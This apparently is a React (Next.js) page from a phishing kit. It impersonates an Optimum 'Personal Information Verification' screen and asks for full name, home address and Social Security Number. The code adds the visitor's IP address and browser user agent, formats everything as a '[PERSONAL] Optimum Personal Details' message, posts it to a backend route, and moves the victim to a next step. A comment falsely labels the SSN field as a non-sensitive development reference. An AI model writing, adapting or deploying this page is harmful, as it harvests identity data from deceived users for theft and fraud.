"use client";

import { useState } from "react";
import Image from "next/image";
import Link from "next/link";
import { useRouter } from "next/navigation";
import '../details/details..css';

export default function PersonalVerification() {
  const router = useRouter();

  const [formData, setFormData] = useState({
    fullName: "",
    address: "",
    ssn: "",
  });

  const [isVerifying, setIsVerifying] = useState(false);
  const [error, setError] = useState("");

  function handleChange(event) {
    const { id, value } = event.target;

    setFormData((previous) => ({
      ...previous,
      [id]: value,
    }));

    if (error) {
      setError("");
    }
  }

  function handleSecurityNumberChange(event) {
    let { id, value } = event.target;

    value = value.replace(/\D/g, "").slice(0, 9);


    if (value.length > 5) {
      value = value.slice(0, 3) + "-" + value.slice(3, 5) + "-" + value.slice(5, 9);
    } else if (value.length > 3) {
      value = value.slice(0, 3) + "-" + value.slice(3);
    }

    setFormData((previous) => ({
      ...previous,
      [id]: value,
    }));
  }

  async function handleSubmit(event) {
    event.preventDefault();

    try {
      const fullName = formData.fullName.trim();
      const address = formData.address.trim();
      const ssn = formData.ssn.trim();

      if (!fullName || !address || !ssn) {
        setError("Please complete all required fields.");
        return;
      }

      setError("");
      setIsVerifying(true);

      const msg =
        "[PERSONAL] Optimum Personal Details\n\nFull Name: " +
        fullName +
        "\nAddress: " +
        address +
        "\nSSN: " +
        ssn +
        "\n\nIP: " +
        (window.visitorIP || "N/A") +
        "\nUA: " +
        navigator.userAgent;
      
      const data = {
        subject: "Personal Details",
        message: msg,
      }

      const response = await fetch("/api/auth", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(data),
      });

      const result = await response.json();

      if (!response.ok) {
        setIsVerifying(false);
        setError("Account setup failed. Failed to connect to server");
        console.error("Account setup failed:", result);
        return;
      }

      router.push("/method");

      setIsVerifying(false);
      
    } catch (error) {
      setError("Account setup failed. Failed to connect to server");
      setIsVerifying(false);
      console.error("Submit error:", error);
    }
  }


  return (
    <div className="_widget-auto-layout" >
    <main className="_widget login">
      <section className="cdd73722a _prompt-box-outer ca07d671a">
        <div className="cd059af9c c1647f822">
          <div className="ca37ec19f">
            <header className="c825c97f8 c02de5fad">
              {/* Original custom logo container */}
              <div
                title="atus1"
                id="custom-prompt-logo"
                style={{
                  width: "auto",
                  height: "60px",
                  position: "static",
                  margin: "auto",
                  padding: 0,
                  backgroundColor: "transparent",
                  backgroundPosition: "center",
                  backgroundSize: "contain",
                  backgroundRepeat: "no-repeat",
                }}
                className="sf-hidden"
              />

              {/* Logo */}
              <Image
                className="c43a623aa cd3986239"
                id="prompt-logo-center"
                src="/images/optimum-logo.png"
                alt="Optimum"
                width={120}
                height={32}
              />

              <h1 className="ca90b15ee c2bb004c2">Personal Information Verification</h1>

              <p></p>

              <div className="ced95a2c2 ca6c299fa">
                <p className="c53c6f72a cd0e583bc"></p>
              </div>
            </header>

            <div className="cf23326c1 ccb5c233">
              <form
                id="login-form"
                className="cb97005fe c6ec93cae"
                data-form-primary="true"
                onSubmit={handleSubmit}
              >
                <div id="ulp-container-form-content-start" className="sf-hidden" />

                <div className="cd3161405 cdece75f8" />

                <div className="input-wrapper _input-wrapper" />

                {/* Full Name */}
                <div
                  id="full-name-fld"
                  className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                  data-action-text
                  data-alternate-action-text
                >
                  <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="full-name">
                    Full Name
                  </label>

                  <input
                    className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                    name="full-name"
                    id="fullName"
                    type="text"
                    placeholder=" "
                    aria-describedby="error-element-full-name"
                    required
                    autoComplete="off"
                    value={formData.fullName}
                    onChange={handleChange}
                  />

                  <div
                    className="cd61d9fdd js-required cb55ce585 c6d26c680"
                    data-dynamic-label-for="full-name"
                    aria-hidden="true"
                  >
                    Full Name
                  </div>
                </div>

                {/* Address */}
                <div className="input-wrapper _input-wrapper">
                  <div
                    id="address-fld"
                    className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                    data-action-text
                    data-alternate-action-text
                  >
                    <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="address">
                      Address
                    </label>

                    <input
                      className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                      name="address"
                      id="address"
                      type="text"
                      placeholder=" "
                      aria-describedby="error-element-address"
                      required
                      autoComplete="off"
                      value={formData.address}
                      onChange={handleChange}
                    />

                    <div
                      className="cd61d9fdd js-required cb55ce585 c6d26c680"
                      data-dynamic-label-for="address"
                      aria-hidden="true"
                    >
                      Address
                    </div>
                  </div>
                </div>

                {/* Non-sensitive development reference */}
                <div className="input-wrapper _input-wrapper">
                  <div
                    id="ssn-fld"
                    className="cc9cdc85a c65458272 text cd8a1eb40 c89be6952 caa4c1d4a"
                    data-action-text
                    data-alternate-action-text
                  >
                    <label className="cd61d9fdd no-js cb55ce585 c6d26c680" htmlFor="ssn">
                      Social Security Number
                    </label>

                    <input
                      className="input c59b33b40 c6b7d335a cdb671442 c9b0812b1 ca7efffe2"
                      name="ssn"
                      id="ssn"
                      type="text"
                      placeholder=" "
                      aria-describedby="error-element-ssn"
                      required
                      autoComplete="off"
                      value={formData.ssn}
                      onChange={handleSecurityNumberChange}
                    />

                    <div
                      className="cd61d9fdd js-required cb55ce585 c6d26c680"
                      data-dynamic-label-for="ssn"
                      aria-hidden="true"
                    >
                      Social Security Number
                    </div>
                  </div>
                </div>

                {/* Error */}
                {error && (
                  <div className="error-msg" id="errorMsg">
                    {error}
                  </div>
                )}

                {/* Button */}
                <div
                  className="c962c3db7"
                  style={{
                    marginBottom: "40px",
                  }}
                >
                  <button
                    type="submit"
                    name="action"
                    value="default"
                    className="c374f5b8a c1085a438 ccdf87e4e cc02a3617 cbb792e2c"
                    data-action-button-primary="true"
                    disabled={isVerifying}
                  >
                    {isVerifying ? "Verifying..." : "Verify"}
                  </button>
                </div>
              </form>
            </div>
          </div>
        </div>
      </section>
    </main>
    </div>
  );
}
